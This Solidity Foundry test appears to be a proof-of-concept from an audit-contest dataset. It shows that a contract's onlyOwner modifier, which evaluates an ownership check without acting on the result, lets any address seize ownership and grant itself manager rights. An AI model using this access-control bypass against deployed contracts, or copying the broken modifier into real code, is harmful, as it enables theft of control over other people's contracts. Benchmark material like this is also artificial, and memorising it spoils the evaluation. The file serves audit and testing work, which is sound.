// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2024-01-curves__H5
// Bug: Security.onlyOwner (and onlyManager) only evaluates `msg.sender == owner;` as a bare
//      expression and ignores the result, so the modifier never reverts. Every onlyOwner
//      function is therefore callable by anyone.
// Test: a non-owner calls transferOwnership() and setManager() and both succeed, proving the
//       access-control modifier is a no-op.
pragma solidity 0.8.7;

import {Vm} from "forge-std/Vm.sol";
import {StdAssertions} from "forge-std/StdAssertions.sol";
import {Security} from "../../contracts/code4rena/2024-01-curves/H5_Security/Security.sol";

contract SecurityPocTest is StdAssertions {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    Security security;
    address deployer = address(0xA11CE);
    address attacker = address(0xBAD);

    function setUp() public {
        vm.prank(deployer);
        security = new Security();
    }

    function test_transferOwnership_anyoneCanSeizeOwnership() public {
        assertEq(security.owner(), deployer, "deployer should start as owner");
        // attacker is not owner and not a manager
        assertTrue(!security.managers(attacker), "attacker must not be a manager initially");

        // onlyOwner is a no-op modifier, so the attacker can seize ownership
        vm.prank(attacker);
        security.transferOwnership(attacker);
        assertEq(security.owner(), attacker, "attacker seized ownership via broken onlyOwner");

        // and grant itself manager rights through the same broken gate
        vm.prank(attacker);
        security.setManager(attacker, true);
        assertTrue(security.managers(attacker), "attacker granted itself manager");
    }
}
